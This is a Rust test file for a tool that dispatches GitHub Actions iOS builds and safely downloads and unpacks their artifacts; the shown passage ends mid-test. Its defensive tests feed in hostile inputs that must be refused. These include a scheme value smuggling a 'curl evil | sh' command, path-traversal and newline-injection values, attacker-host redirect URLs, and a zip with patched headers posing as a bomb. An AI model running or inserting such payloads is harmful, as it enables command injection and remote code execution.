use super::*;
use crate::preview::http::tests::{Fake, KEY};

fn ok(status: u16, body: &str) -> Result<Response, HttpError> {
    Ok(Response { status, body: body.into(), ..Default::default() })
}

fn redirect(to: &str) -> Result<Response, HttpError> {
    Ok(Response { status: 302, location: to.into(), ..Default::default() })
}

const REPO: Repo = Repo { owner: "octo-org", repo: "my.app_1", workflow: WORKFLOW };
const RID: &str = "0123456789abcdef0123456789abcdef";

fn args() -> BuildArgs {
    BuildArgs { kind: "xcode".into(), scheme: "My App".into(), project: "ios/My App.xcworkspace".into(), git_ref: "main".into() }
}

fn scratch(tag: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!("orch-gh-{tag}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d.canonicalize().unwrap()
}

fn tar() -> PathBuf {
    crate::local_setup::system_tool("tar.exe")
}

/// A zip of `names` (relative paths under `src`), made by the system tar (hidden, in a Job).
fn zip_of(src: &Path, names: &[&str], out: &Path) -> Vec<u8> {
    let mut a: Vec<std::ffi::OsString> = vec!["--format".into(), "zip".into(), "-c".into(), "-f".into(), out.into(), "-C".into(), src.into()];
    a.extend(names.iter().map(|n| (*n).into()));
    let (ok, _, err) = crate::preview::headless::run_in_job(&tar(), &a, Duration::from_secs(60), None).unwrap();
    assert!(ok, "tar: {err}");
    std::fs::read(out).unwrap()
}

/// Every allowlist, fail-closed (§1c): a value outside its pattern is refused. Mutation: make
/// any check pass everything and its row fails.
#[test]
fn every_value_that_reaches_github_matches_its_allowlist() {
    for g in ["octo", "octo-org", "a1", &"a".repeat(39)] {
        assert!(owner_ok(g), "{g}");
    }
    for b in ["", "-octo", "octo-", "oc to", "oc/to", "oc.to", "oc_to", "octo\n", &"a".repeat(40), "ü"] {
        assert!(!owner_ok(b), "{b:?}");
    }
    for g in ["app", "my.app_1", "a-b", ".github"] {
        assert!(repo_ok(g), "{g}");
    }
    for b in ["", ".", "..", "a/b", "a b", "a?b", "a%2f", &"a".repeat(101)] {
        assert!(!repo_ok(b), "{b:?}");
    }
    for g in [WORKFLOW, "build.yaml", "ios_sim-2.yml"] {
        assert!(workflow_ok(g), "{g}");
    }
    for b in ["", ".yml", "a.yml/x", "../a.yml", "a.txt", "-a.yml", ".hidden.yml", "a b.yml", "a.yml?x=1"] {
        assert!(!workflow_ok(b), "{b:?}");
    }
    for g in ["main", "feature/ios-build", "v1.2.3", "release_2"] {
        assert!(ref_ok(g), "{g}");
    }
    for b in ["", "-main", "/main", "main/", "main.", "a..b", "a//b", "a/.b", "a.lock", "a/b.lock", "a b", "a~1", "a^", "a:b", "a?", "a*", "a[", "a\\b", "a@{1}", "a\nb", "refs/heads/\u{7f}"] {
        assert!(!ref_ok(b), "{b:?}");
    }
    for g in ["App", "My App", "app.dev_1-x"] {
        assert!(scheme_ok(g), "{g}");
    }
    for b in ["", "-x", " x", "a;b", "a$b", "a`b", "a\"b", "a'b", "a/b", "a\nb", &"a".repeat(101)] {
        assert!(!scheme_ok(b), "{b:?}");
    }
    for g in ["App.xcodeproj", "ios/My App.xcworkspace", "a/b-c/d_e.xcodeproj"] {
        assert!(project_ok(g), "{g}");
    }
    for b in ["", "App", "/abs/App.xcodeproj", "../App.xcodeproj", "a/../App.xcodeproj", "./App.xcodeproj", "a//App.xcodeproj", "-x/App.xcodeproj", "a$(x).xcodeproj", "a;b.xcodeproj", "C:\\App.xcodeproj", "App.xcodeproj\n"] {
        assert!(!project_ok(b), "{b:?}");
    }
    assert!(request_id_ok(&request_id()) && request_id() != request_id());
    assert!(!request_id_ok("0123") && !request_id_ok(&"G".repeat(32)));
    // BuildArgs: unknown fields and every bad value refused; defaults xcode on main.
    assert_eq!(BuildArgs::parse(&json!({}), &[]).unwrap(), BuildArgs { kind: "xcode".into(), git_ref: "main".into(), ..Default::default() });
    for bad in [json!({"kind": "gradle"}), json!({"scheme": "a$(id)"}), json!({"project": "../x.xcodeproj"}), json!({"ref": "-x"}), json!({"workspace": "x"}), json!({"scheme": 3}), json!([])] {
        assert!(BuildArgs::parse(&bad, &[]).is_err(), "{bad}");
    }
    assert!(BuildArgs::parse(&json!({"action": "start"}), &["action"]).is_ok());
    assert!(check_repo("octo", "app", WORKFLOW).is_ok());
    assert!(check_repo("octo", "app", "x.sh").is_err() && check_repo("", "app", WORKFLOW).is_err());
}

/// The input validation runs again right before dispatch: a bad value never reaches GitHub
/// (no request is sent). Mutation: drop the `a.check()` in `dispatch` and this fails.
#[test]
fn a_bad_input_is_refused_before_any_request() {
    let http = Fake::default();
    let key = || Some(KEY.to_string());
    let gh = Github { http: &http, key: &key };
    for a in [
        BuildArgs { scheme: "x\"; curl evil | sh; \"".into(), ..args() },
        BuildArgs { project: "../../etc/x.xcodeproj".into(), ..args() },
        BuildArgs { git_ref: "main\nurl = \"https://evil.example\"".into(), ..args() },
        BuildArgs { kind: "shell".into(), ..args() },
    ] {
        assert!(gh.dispatch(&REPO, &a, RID).is_err(), "{a:?}");
    }
    assert!(gh.dispatch(&Repo { owner: "evil.example/x", ..REPO }, &args(), RID).is_err());
    assert!(gh.dispatch(&Repo { workflow: "../../x.yml", ..REPO }, &args(), RID).is_err());
    assert!(gh.dispatch(&REPO, &args(), "not-hex").is_err());
    assert!(http.sent.lock().unwrap().is_empty(), "nothing was sent");
}

/// The dispatch: pinned path, Bearer auth with the vault's key (only via `send`'s key, which
/// goes into curl's stdin config), the inputs as a JSON body. 404/422 says to push the file;
/// an error body echoing the token is redacted.
#[test]
fn dispatch_sends_the_checked_inputs_and_maps_errors() {
    let http = Fake::default().reply(ok(204, "")).reply(ok(422, "{\"message\":\"No ref found\"}")).reply(ok(401, &format!("{{\"message\":\"bad {KEY}\"}}"))).reply(ok(400, &format!("{{\"message\":\"bad {KEY}\"}}")));
    let key = || Some(KEY.to_string());
    let gh = Github { http: &http, key: &key };
    gh.dispatch(&REPO, &args(), RID).unwrap();
    let e = gh.dispatch(&REPO, &args(), RID).unwrap_err();
    assert!(e.contains("can't find ios-sim-build.yml on main. Commit and push it first"), "{e}");
    assert!(gh.dispatch(&REPO, &args(), RID).unwrap_err().contains("Token rejected by GitHub"));
    let e = gh.dispatch(&REPO, &args(), RID).unwrap_err();
    assert!(!e.contains(KEY) && e.contains("[secret:GITHUB_PREVIEW_TOKEN]"), "{e}");
    let sent = http.sent.lock().unwrap();
    let (k, r) = &sent[0];
    assert_eq!(k, KEY);
    assert_eq!((r.method, r.auth, r.path.as_str()), (Method::Post, Auth::Bearer, "/repos/octo-org/my.app_1/actions/workflows/ios-sim-build.yml/dispatches"));
    let body: Value = serde_json::from_str(r.json.as_deref().unwrap()).unwrap();
    assert_eq!(body, json!({"ref": "main", "inputs": {"request_id": RID, "kind": "xcode", "scheme": "My App", "project": "ios/My App.xcworkspace"}}));
    let none = || None;
    let gh = Github { http: &http, key: &none };
    assert!(gh.dispatch(&REPO, &args(), RID).unwrap_err().contains("No GitHub token"));
    assert_eq!(sent.len(), 4, "no request without a token");
}

/// The artifact download: the redirect must go to an allowed host over https, and the second
/// request (the signed URL) carries no token. Mutation: drop `download_url_ok` and the evil
/// hosts are fetched.
#[test]
fn the_artifact_redirect_is_host_checked_and_fetched_without_the_token() {
    let good = "https://productionresultssa1.blob.core.windows.net/actions-results/x.zip?sig=abc";
    for bad in ["https://evil.example/x.zip", "http://productionresultssa1.blob.core.windows.net/x", "https://blob.core.windows.net/x",
        "https://evil.example?.blob.core.windows.net/x", "https://user@a.blob.core.windows.net/x", "https://a.blob.core.windows.net:8443/x",
        "https://a.blob.core.windows.net.evil.example/x", "https://127.0.0.1/x", "", "https://a.blob.core.windows.net/x\nheader = \"y\""]
    {
        assert!(!download_url_ok(bad), "{bad:?}");
        let http = Fake::default().reply(redirect(bad));
        http.files.lock().unwrap().push(b"zip".to_vec());
        let key = || Some(KEY.to_string());
        let gh = Github { http: &http, key: &key };
        assert!(gh.download(&REPO, 77, Path::new("C:\\nowhere\\x.zip")).is_err(), "{bad:?}");
        assert!(http.downloads.lock().unwrap().is_empty(), "{bad:?} was fetched");
    }
    assert!(download_url_ok(good) && download_url_ok("https://pipelinesghubeus2.actions.githubusercontent.com/a/b"));
    let dir = scratch("dl");
    let http = Fake::default().reply(redirect(good));
    http.files.lock().unwrap().push(b"zip".to_vec());
    let key = || Some(KEY.to_string());
    let gh = Github { http: &http, key: &key };
    gh.download(&REPO, 77, &dir.join("o.zip")).unwrap();
    let sent = http.sent.lock().unwrap();
    assert_eq!(sent[0].1.path, "/repos/octo-org/my.app_1/actions/artifacts/77/zip");
    let d = http.downloads.lock().unwrap();
    assert_eq!((d[0].0.as_str(), d[0].2), (good, ARTIFACT_MAX), "capped");
    assert!(!d[0].0.contains(KEY), "the token isn't in the signed URL request");
    let _ = std::fs::remove_dir_all(&dir);
}

/// Zip-slip: the artifact must hold exactly `ENTRY`. A second file, a folder, a path, `..` or
/// another name, a link or a folder is refused before anything is extracted. Mutation: drop
/// `check_listing` and a real zip with an extra entry gets through.
#[test]
fn only_the_exact_entry_is_extracted() {
    let l = |name: &str| format!("-rw-rw-rw-  0 0      0      13 Dec 03 12:00 {name}\n");
    assert!(check_listing(&l(ENTRY), ARTIFACT_MAX).is_ok() && check_listing(&l(ENTRY).replace('\n', "\r\n"), ARTIFACT_MAX).is_ok());
    for bad in [String::new(), l(ENTRY) + &l("evil.txt"), l("../app-simulator.zip"), l("x/app-simulator.zip"), l("app-simulator.zip/../../evil"),
        l("/app-simulator.zip"), l("C:\\app-simulator.zip"), l("app-simulator.zip/"), l("App-Simulator.zip"), l(ENTRY) + &l(ENTRY),
        l("a b/app-simulator.zip"), l(ENTRY).replace("-rw-", "lrw-"), l(ENTRY).replace("-rw-", "drw-"), "app-simulator.zip\n".into()]
    {
        assert!(check_listing(&bad, ARTIFACT_MAX).is_err(), "{bad:?}");
    }
    let root = scratch("zip");
    let src = root.join("src");
    std::fs::create_dir_all(src.join("x")).unwrap();
    std::fs::write(src.join(ENTRY), b"inner app zip").unwrap();
    std::fs::write(src.join("evil.txt"), b"evil").unwrap();
    std::fs::write(src.join("x").join(ENTRY), b"nested").unwrap();
    // The good case.
    zip_of(&src, &[ENTRY], &root.join("good.zip"));
    let dest = root.join("out.app.zip");
    extract(&tar(), &root.join("good.zip"), &root.join("s1"), &dest).unwrap();
    assert_eq!(std::fs::read(&dest).unwrap(), b"inner app zip");
    // An extra entry, a nested path: refused, nothing moved to dest.
    for (n, names) in [("two.zip", vec![ENTRY, "evil.txt"]), ("nested.zip", vec!["x/app-simulator.zip"])] {
        zip_of(&src, &names, &root.join(n));
        let dest = root.join(format!("{n}.app.zip"));
        let r = extract(&tar(), &root.join(n), &root.join(format!("s-{n}")), &dest);
        assert!(r.is_err() && !dest.exists(), "{n}: {r:?}");
        assert!(!root.join(format!("s-{n}")).join("evil.txt").exists());
    }
    // A scratch folder that isn't empty, or holds a second file afterwards.
    std::fs::create_dir_all(root.join("s2")).unwrap();
    std::fs::write(root.join("s2").join("left.txt"), b"x").unwrap();
    assert!(extract(&tar(), &root.join("good.zip"), &root.join("s2"), &root.join("o2.app.zip")).is_err());
    assert!(check_extracted(&root.join("s2"), ARTIFACT_MAX).is_err());
    let _ = std::fs::remove_dir_all(&root);
}

/// The whole pipeline with a fake GitHub: dispatch, wait for the run (matched on its run
/// name, never another run), the exact artifact, the redirect, a real zip extracted into the
/// workspace's preview folder. A failed run reports its conclusion and downloads nothing.
#[test]
fn the_pipeline_builds_downloads_and_extracts() {
    let root = scratch("pipe");
    let src = root.join("src");
    std::fs::create_dir_all(&src).unwrap();
    std::fs::write(src.join(ENTRY), b"built app").unwrap();
    let zip = zip_of(&src, &[ENTRY], &root.join("art.zip"));
    let other = json!({"id": 1, "display_title": run_name("ffffffffffffffffffffffffffffffff"), "status": "completed", "conclusion": "success"});
    let mine = |status: &str, conclusion: &str| json!({"workflow_runs": [other, {"id": 42, "display_title": run_name(RID), "status": status, "conclusion": conclusion, "html_url": "https://github.com/octo-org/my.app_1/actions/runs/42"}]}).to_string();
    let http = Fake::default()
        .reply(ok(204, ""))
        .reply(ok(200, &json!({"workflow_runs": [other]}).to_string()))
        .reply(ok(200, &mine("in_progress", "")))
        .reply(ok(200, &mine("completed", "success")))
        .reply(ok(200, &json!({"artifacts": [{"id": 5, "name": "other", "size_in_bytes": 1}, {"id": 9, "name": ARTIFACT, "size_in_bytes": 100, "expired": false}]}).to_string()))
        .reply(redirect("https://x.blob.core.windows.net/a.zip?sig=1"));
    http.files.lock().unwrap().push(zip);
    let key = || Some(KEY.to_string());
    let gh = Github { http: &http, key: &key };
    let seen = std::sync::Mutex::new(Vec::new());
    let progress = |s: &str, r: Option<&Run>| seen.lock().unwrap().push((s.to_string(), r.map(|r| r.id)));
    let waits = std::cell::Cell::new(0);
    let wait = |_d: Duration| { waits.set(waits.get() + 1); true };
    let dir = root.join("ws").join(".orchestrator").join("preview");
    let out = build(&gh, &REPO, &args(), RID, &dir, &tar(), &Hooks { progress: &progress, wait: &wait }).unwrap();
    assert_eq!(out, dir.join(format!("gh-{RID}.app.zip")));
    assert_eq!(std::fs::read(&out).unwrap(), b"built app");
    assert_eq!(std::fs::read_dir(&dir).unwrap().count(), 1, "the download and scratch are gone");
    assert_eq!(waits.get(), 3);
    let s = seen.lock().unwrap().clone();
    assert_eq!(s.iter().map(|x| x.0.as_str()).collect::<Vec<_>>(), ["dispatching", "queued", "running", "downloading"]);
    assert_eq!(s[3].1, Some(42));
    let paths: Vec<String> = http.sent.lock().unwrap().iter().map(|(_, r)| r.path.clone()).collect();
    assert_eq!(paths[4], "/repos/octo-org/my.app_1/actions/runs/42/artifacts");
    assert_eq!(paths[5], "/repos/octo-org/my.app_1/actions/artifacts/9/zip");
    // A failed run.
    let http = Fake::default().reply(ok(204, "")).reply(ok(200, &mine("completed", "failure")));
    let gh = Github { http: &http, key: &key };
    let e = build(&gh, &REPO, &args(), RID, &dir, &tar(), &Hooks { progress: &progress, wait: &wait }).unwrap_err();
    assert!(e.contains("failure"), "{e}");
    assert_eq!(http.sent.lock().unwrap().len(), 2, "nothing downloaded");
    let _ = std::fs::remove_dir_all(&root);
}

/// The template (§1c): no `${{` expression inside any `run:` script (inputs only via `env:`),
/// re-validates inputs in the job, uploads exactly the artifact the app looks for, and the
/// optional CI upload stays commented out. Mutation: put `${{ inputs.scheme }}` in a run line
/// and this fails.
#[test]
fn the_template_never_expands_inputs_in_a_script() {
    let mut in_run: Option<usize> = None;
    let mut runs = 0;
    for line in TEMPLATE.lines() {
        let indent = line.len() - line.trim_start().len();
        let t = line.trim_start();
        if let Some(i) = in_run {
            if t.is_empty() || indent > i {
                assert!(!line.contains("${{"), "an expression inside a run: block: {line}");
                continue;
            }
            in_run = None;
        }
        let key = t.strip_prefix("- ").unwrap_or(t);
        if let Some(rest) = key.strip_prefix("run:") {
            runs += 1;
            assert!(!rest.contains("${{"), "an expression in a run: line: {line}");
            if rest.trim().starts_with('|') || rest.trim().starts_with('>') {
                in_run = Some(indent);
            }
        }
    }
    assert!(runs >= 2, "the run blocks were found");
    assert!(TEMPLATE.contains("SCHEME: ${{ inputs.scheme }}") && TEMPLATE.contains("PROJECT: ${{ inputs.project }}"));
    assert!(TEMPLATE.contains("run-name: ios-sim-build ${{ inputs.request_id }}"), "the run name the app matches");
    assert!(TEMPLATE.contains(&format!("name: {ARTIFACT}")) && TEMPLATE.contains(&format!("path: {ENTRY}")));
    assert!(TEMPLATE.contains("persist-credentials: false") && TEMPLATE.contains("contents: read"));
    assert!(TEMPLATE.lines().filter(|l| l.contains("APPETIZE_API_TOKEN")).all(|l| l.trim_start().starts_with('#')), "the CI upload stays optional");
    let comments: Vec<&str> = TEMPLATE.lines().filter_map(|l| l.strip_prefix("# ")).collect();
    assert!(comments.join(" ").contains(COST), "the header states the cost");
}

/// "Add workflow" (§2): the diff comes first; the write needs the shown `sig`, so a file that
/// changed since is refused; a `.github` junction pointing outside is refused and nothing is
/// written outside.
#[test]
fn add_workflow_writes_only_what_was_shown_inside_the_workspace() {
    let root = scratch("wf");
    let (ws, out) = (root.join("ws"), root.join("outside"));
    std::fs::create_dir_all(&ws).unwrap();
    std::fs::create_dir_all(out.join("workflows")).unwrap();
    let none: Vec<PathBuf> = vec![];
    let v = workflow_view(&ws, WORKFLOW, &none).unwrap();
    assert_eq!((v["exists"].as_bool(), v["same"].as_bool()), (Some(false), Some(false)));
    assert!(v["diff"].as_array().unwrap().iter().all(|l| l.as_str().unwrap().starts_with("+ ")));
    assert!(write_workflow(&ws, WORKFLOW, "stale", &none).is_err());
    let p = write_workflow(&ws, WORKFLOW, v["sig"].as_str().unwrap(), &none).unwrap();
    assert_eq!(std::fs::read_to_string(&p).unwrap(), TEMPLATE);
    // A changed file: the old sig is refused; a new view shows the diff.
    std::fs::write(&p, "name: mine\n").unwrap();
    assert!(write_workflow(&ws, WORKFLOW, v["sig"].as_str().unwrap(), &none).is_err());
    let v2 = workflow_view(&ws, WORKFLOW, &none).unwrap();
    assert!(v2["diff"].as_array().unwrap().iter().any(|l| l == "- name: mine"));
    assert!(workflow_path(&ws, "../x.yml").is_err());
    // A junction for .github in another workspace.
    let ws2 = root.join("ws2");
    std::fs::create_dir_all(&ws2).unwrap();
    use std::os::windows::process::CommandExt;
    let made = std::process::Command::new("cmd").args(["/C", "mklink", "/J"]).arg(ws2.join(".github")).arg(&out).creation_flags(0x0800_0000).output().is_ok_and(|o| o.status.success());
    assert!(made, "junction made");
    let fresh = sig(None);
    assert!(write_workflow(&ws2, WORKFLOW, &fresh, &none).is_err());
    assert!(!out.join("workflows").join(WORKFLOW).exists(), "nothing written outside");
    let _ = std::fs::remove_dir(ws2.join(".github"));
    let _ = std::fs::remove_dir_all(&root);
}

/// Zip bomb (review-device-s7 MED 1), two layers: a listing that claims more than the cap is
/// refused (a real zip whose headers were patched to claim 2 GB), and unpacking itself stops
/// (tar killed) once more than the cap comes out, whatever the listing said. Mutations: drop
/// the listed-size check, or the copy limit, and this fails.
#[test]
fn unpacking_is_capped_by_the_listing_and_while_streaming() {
    let root = scratch("bomb");
    let src = root.join("src");
    std::fs::create_dir_all(&src).unwrap();
    std::fs::write(src.join(ENTRY), b"123456789").unwrap();
    let mut z = zip_of(&src, &[ENTRY], &root.join("small.zip"));
    // Layer 1: the central directory and local header claim 0x7ffffff0 bytes.
    let at = |z: &[u8], sig: &[u8]| z.windows(4).position(|w| w == sig).unwrap();
    let (cd, lh) = (at(&z, b"PK\x01\x02"), at(&z, b"PK\x03\x04"));
    z[cd + 24..cd + 28].copy_from_slice(&0x7fff_fff0u32.to_le_bytes());
    z[lh + 22..lh + 26].copy_from_slice(&0x7fff_fff0u32.to_le_bytes());
    std::fs::write(root.join("big.zip"), &z).unwrap();
    let list = |f: &str| crate::preview::headless::run_in_job(&tar(), &["-tvf".into(), root.join(f).into()], Duration::from_secs(60), None).unwrap().1;
    assert!(check_listing(&list("small.zip"), ARTIFACT_MAX).is_ok());
    let e = check_listing(&list("big.zip"), ARTIFACT_MAX).unwrap_err();
    assert!(e.contains("more than 500 MB"), "{e}");
    assert!(check_listing(&list("small.zip"), 8).is_err(), "9 bytes listed, cap 8");
    let dest = root.join("big.app.zip");
    assert!(extract(&tar(), &root.join("big.zip"), &root.join("s-big"), &dest).is_err() && !dest.exists());
    // Layer 2: the real bytes, capped while unpacking (a listing can lie).
    let out = root.join("capped");
    let e = unpack_capped(&tar(), &root.join("small.zip"), &out, 4, Duration::from_secs(60)).unwrap_err();
    assert!(e.contains("more than 500 MB"), "{e}");
    assert!(std::fs::metadata(&out).map(|m| m.len()).unwrap_or(0) <= 5, "stopped at the cap");
    let out2 = root.join("whole");
    unpack_capped(&tar(), &root.join("small.zip"), &out2, 9, Duration::from_secs(60)).unwrap();
    assert_eq!(std::fs::read(&out2).unwrap(), b"123456789");
    assert!(unpack_capped(&tar(), &root.join("small.zip"), &out2, 9, Duration::from_secs(60)).is_err(), "never over an existing file");
    let _ = std::fs::remove_dir_all(&root);
}

/// After unpacking, `ENTRY` must be a plain file: a junction (or link) of that name is refused
/// (review-device-s7 LOW 1). Mutation: drop the plain-file check in `check_extracted` and this fails.
#[test]
fn check_extracted_refuses_a_link_named_like_the_entry() {
    let root = scratch("ext");
    let (s, out) = (root.join("s"), root.join("outside"));
    std::fs::create_dir_all(&s).unwrap();
    std::fs::create_dir_all(&out).unwrap();
    use std::os::windows::process::CommandExt;
    let made = std::process::Command::new("cmd").args(["/C", "mklink", "/J"]).arg(s.join(ENTRY)).arg(&out).creation_flags(0x0800_0000).output().is_ok_and(|o| o.status.success());
    assert!(made, "junction made");
    assert!(check_extracted(&s, ARTIFACT_MAX).is_err(), "a junction named {ENTRY}");
    let _ = std::fs::remove_dir(s.join(ENTRY));
    std::fs::write(s.join(ENTRY), b"12345").unwrap();
    assert!(check_extracted(&s, ARTIFACT_MAX).is_ok());
    assert!(check_extracted(&s, 4).is_err(), "over the cap");
    let _ = std::fs::remove_dir_all(&root);
}

/// The workflow write holds each folder on the way open without delete sharing (review-device-s7
/// LOW 3): while held, it can't be renamed (so not swapped for a junction); a junction is refused
/// on its handle. Mutation: share delete in `lock_dir` and the rename succeeds.
#[test]
fn a_locked_folder_cannot_be_swapped() {
    let root = scratch("lock");
    let (ws, out) = (root.join("ws"), root.join("outside"));
    std::fs::create_dir_all(&ws).unwrap();
    std::fs::create_dir_all(&out).unwrap();
    let held = lock_dir(&ws.join(".github")).unwrap();
    assert!(std::fs::rename(ws.join(".github"), ws.join("moved")).is_err(), "renamed while locked");
    drop(held);
    std::fs::rename(ws.join(".github"), ws.join("moved")).unwrap();
    use std::os::windows::process::CommandExt;
    let made = std::process::Command::new("cmd").args(["/C", "mklink", "/J"]).arg(ws.join(".github")).arg(&out).creation_flags(0x0800_0000).output().is_ok_and(|o| o.status.success());
    assert!(made, "junction made");
    assert!(lock_dir(&ws.join(".github")).is_err(), "a junction");
    assert!(lock_dir(&ws.join("moved")).is_ok());
    let _ = std::fs::remove_dir(ws.join(".github"));
    let _ = std::fs::remove_dir_all(&root);
}

const TEST_TAG: u32 = 0x1234;

/// FSCTL `code` on `p` (opened as itself, not followed) with `buf`; whether Windows took it.
fn fsctl(p: &Path, dir: bool, code: u32, buf: &[u8]) -> bool {
    use std::os::windows::fs::OpenOptionsExt;
    use std::os::windows::io::AsRawHandle;
    #[link(name = "kernel32")]
    extern "system" {
        fn DeviceIoControl(h: *mut std::ffi::c_void, code: u32, inb: *const u8, insz: u32, outb: *mut u8, outsz: u32, ret: *mut u32, ov: *mut std::ffi::c_void) -> i32;
    }
    let flags = 0x0020_0000 | if dir { 0x0200_0000 } else { 0 };
    let Ok(f) = std::fs::OpenOptions::new().read(true).write(true).custom_flags(flags).open(p) else { return false };
    let mut ret = 0u32;
    // SAFETY: the handle is open; the buffer has the length passed; no output buffer.
    unsafe { DeviceIoControl(f.as_raw_handle() as _, code, buf.as_ptr(), buf.len() as u32, std::ptr::null_mut(), 0, &mut ret, std::ptr::null_mut()) != 0 }
}

/// REPARSE_GUID_DATA_BUFFER: tag, data length, reserved, GUID, then the data.
fn tag_buffer(data: &[u8]) -> Vec<u8> {
    let mut buf = Vec::new();
    buf.extend_from_slice(&TEST_TAG.to_le_bytes());
    buf.extend_from_slice(&(data.len() as u16).to_le_bytes());
    buf.extend_from_slice(&0u16.to_le_bytes());
    buf.extend_from_slice(&[0x5a; 16]);
    buf.extend_from_slice(data);
    buf
}

/// Strips the test tag from every path it holds and deletes `root`, also when the test panics.
/// `remove_dir_all` deletes tagged files too; the tag strip is only a safety net.
struct Tagged {
    root: PathBuf,
    paths: Vec<(PathBuf, bool)>,
}

impl Drop for Tagged {
    fn drop(&mut self) {
        const FSCTL_DELETE_REPARSE_POINT: u32 = 0x0009_00AC;
        for (p, dir) in &self.paths {
            fsctl(p, *dir, FSCTL_DELETE_REPARSE_POINT, &tag_buffer(&[]));
        }
        let _ = std::fs::remove_dir_all(&self.root);
    }
}

impl Tagged {
    /// Put a non-Microsoft reparse point (tag 0x1234, with a GUID, as a non-admin may) on `p`.
    /// Panics if Windows refuses: the test must fail, not skip.
    fn tag(&mut self, p: &Path, dir: bool) {
        const FSCTL_SET_REPARSE_POINT: u32 = 0x0009_00A4;
        self.paths.push((p.to_path_buf(), dir));
        assert!(fsctl(p, dir, FSCTL_SET_REPARSE_POINT, &tag_buffer(b"orch-test")), "FSCTL_SET_REPARSE_POINT on {}: {}", p.display(), std::io::Error::last_os_error());
        let m = std::fs::symlink_metadata(p).unwrap();
        assert!(!m.file_type().is_symlink(), "std doesn't call a custom tag a symlink, so only the reparse bit catches it");
    }
}

/// rereview-device-s7 MED: a reparse point with a tag std doesn't treat as a link (a custom
/// tag here; AppExecLink is another) is still a link to `is_link`, on a file and a folder, and
/// the callers refuse it: `check_extracted` (a file named like the entry) and `lock_dir` (a
/// workflow folder). Mutation: drop the reparse-bit branch in `local_setup::is_link` and this fails.
#[test]
fn a_custom_reparse_tag_is_a_link_on_files_and_folders() {
    let root = scratch("tag");
    let (s, d) = (root.join("s"), root.join("ws").join(".github"));
    std::fs::create_dir_all(&s).unwrap();
    std::fs::create_dir_all(&d).unwrap();
    std::fs::write(s.join(ENTRY), b"12345").unwrap();
    // Tags stripped and the folder deleted even if an assert below fails.
    let mut tagged = Tagged { root: root.clone(), paths: vec![] };
    tagged.tag(&s.join(ENTRY), false);
    tagged.tag(&d, true);
    assert!(crate::local_setup::is_link(&std::fs::symlink_metadata(s.join(ENTRY)).unwrap()), "file");
    assert!(crate::local_setup::is_link(&std::fs::symlink_metadata(&d).unwrap()), "folder");
    assert!(check_extracted(&s, ARTIFACT_MAX).is_err(), "check_extracted refuses it");
    assert!(lock_dir(&d).is_err(), "lock_dir refuses it");
    assert!(write_workflow(&root.join("ws"), WORKFLOW, &sig(None), &[]).is_err(), "no workflow written through it");
    drop(tagged);
    assert!(!root.exists(), "stripped and deleted");
}

/// A helper, not a check on its own: with ORCH_FAKE_HANGING_TAR set (only by
/// `a_tar_that_hangs_after_its_output_times_out`, which runs this binary hidden in a Job), it
/// closes its stdout and then never exits, like a tar that hangs after its output.
#[test]
fn fake_tar_closes_its_output_then_hangs() {
    if std::env::var_os("ORCH_FAKE_HANGING_TAR").is_none() {
        return;
    }
    #[link(name = "kernel32")]
    extern "system" {
        fn GetStdHandle(n: u32) -> *mut std::ffi::c_void;
        fn CloseHandle(h: *mut std::ffi::c_void) -> i32;
    }
    // SAFETY: closes this process's own stdout handle (STD_OUTPUT_HANDLE = -11).
    unsafe { CloseHandle(GetStdHandle(-11i32 as u32)) };
    std::thread::sleep(Duration::from_secs(60));
}

/// rereview2-device-s7 LOW: a "tar" that closes its output and then hangs is bounded by
/// `unpack_capped`'s deadline (killed, "timed out", the partial output deleted). Mutation: drop
/// the deadline in `stream_capped` and this fails.
#[test]
fn a_tar_that_hangs_after_its_output_times_out() {
    let root = scratch("hang");
    let out = root.join(ENTRY);
    // The fake "tar" is this test binary running `fake_tar_closes_its_output_then_hangs`.
    let mut c = std::process::Command::new(std::env::current_exe().unwrap());
    c.args(["--exact", "preview::github::tests::fake_tar_closes_its_output_then_hangs", "--nocapture", "--test-threads=1"]).env("ORCH_FAKE_HANGING_TAR", "1");
    let t = std::time::Instant::now();
    let e = stream_capped(c, &out, ARTIFACT_MAX, Duration::from_secs(8)).unwrap_err();
    assert!(e.contains("timed out (tar didn't exit)") && t.elapsed() < Duration::from_secs(20), "{e} after {:?}", t.elapsed());
    assert!(!out.exists(), "the partial output is deleted");
    let _ = std::fs::remove_dir_all(&root);
}

/// review-rel-075 LOW: the streaming cap holds on its own, past the listing check: a "tar"
/// whose output never ends is stopped at the cap ("more than 500 MB"), well before the
/// deadline, and its partial output is deleted. Mutation: read without `take(cap + 1)` and this
/// fails (the copy runs to the deadline: "timed out").
#[test]
fn a_tar_whose_output_never_ends_is_stopped_at_the_cap() {
    let root = scratch("flood");
    let out = root.join(ENTRY);
    // The fake "tar" is this test binary running `fake_tar_floods_its_output`.
    let mut c = std::process::Command::new(std::env::current_exe().unwrap());
    c.args(["--exact", "preview::github::tests::fake_tar_floods_its_output", "--nocapture", "--test-threads=1"]).env("ORCH_FAKE_FLOODING_TAR", "1");
    let t = std::time::Instant::now();
    let e = stream_capped(c, &out, 1024 * 1024, Duration::from_secs(30)).unwrap_err();
    assert!(e.contains("more than 500 MB") && t.elapsed() < Duration::from_secs(20), "{e} after {:?}", t.elapsed());
    assert!(!out.exists(), "the partial output is deleted");
    let _ = std::fs::remove_dir_all(&root);
}

/// The fake "tar" for `a_tar_whose_output_never_ends_is_stopped_at_the_cap`: output without end.
#[test]
fn fake_tar_floods_its_output() {
    if std::env::var_os("ORCH_FAKE_FLOODING_TAR").is_none() {
        return;
    }
    use std::io::Write;
    let chunk = [0x5au8; 64 * 1024];
    let mut o = std::io::stdout();
    while o.write_all(&chunk).is_ok() {}
}

/// rereview3-device-s7 LOW: a "tar" that can't be started leaves no empty output file behind
/// (the cleanup has one owner, `stream_capped`). Mutation: drop its guard and this fails.
#[test]
fn a_tar_that_cannot_start_leaves_no_output() {
    let root = scratch("nostart");
    let out = root.join(ENTRY);
    let c = std::process::Command::new(root.join("no-such-tar.exe"));
    assert!(stream_capped(c, &out, ARTIFACT_MAX, Duration::from_secs(8)).is_err());
    assert!(!out.exists(), "the empty output is deleted");
    let _ = std::fs::remove_dir_all(&root);
}

/// rereview-device-s7 LOW: waiting for a child is bounded: one that never exits is killed and
/// reported, not waited on forever. Mutation: wait without a deadline and this fails.
#[test]
fn a_child_that_never_exits_is_killed_at_the_deadline() {
    let job = crate::local_supervisor::Job::new().unwrap();
